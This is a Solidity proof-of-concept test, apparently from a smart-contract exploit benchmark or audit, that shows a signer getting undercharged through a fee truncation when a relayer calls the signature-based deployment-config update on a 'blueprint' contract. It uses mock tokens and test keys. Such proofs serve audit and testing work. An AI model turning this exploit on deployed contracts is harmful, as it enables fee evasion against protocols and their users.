// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9118_L07_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    address private signer;
    address private relayer = address(0xCAFE);
    address private worker = address(0xBEEF);

    bytes32 private constant PROJECT_ID = bytes32(uint256(0x1234));
    string private constant PROPOSAL = "proposal";
    string private constant SERVER = "server";
    string private constant UPDATED = "updated-config";
    string private constant UPDATE_SERVER = "app.crestal.network";

    function exploit() internal override {
        signer = vm.addr(PK);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configure();
        bytes32 requestID = _createDeployment();
        _workerPickup(requestID);
        _approveAndMint();

        bytes32 digest = blueprint.getRequestDeploymentDigest(PROJECT_ID, UPDATED, UPDATE_SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeSigner = mockToken.balanceOf(signer);
        uint256 beforeFee = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(relayer);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), PROJECT_ID, requestID, UPDATED, sig
        );

        uint256 spent = beforeSigner - mockToken.balanceOf(signer);
        uint256 received = mockToken.balanceOf(blueprint.feeCollectionWalletAddress()) - beforeFee;

        assertEq(spent, 100, "signer should be undercharged to 100");
        assertEq(received, 100, "fee wallet should receive truncated 100");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 150);
    }

    function _createDeployment() private returns (bytes32 requestID) {
        vm.prank(signer);
        requestID = blueprint.createAgentWithToken(
            PROJECT_ID, PROPOSAL, address(0), SERVER, address(mockToken)
        );
    }

    function _workerPickup(bytes32 requestID) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(PROJECT_ID, requestID);
    }

    function _approveAndMint() private {
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
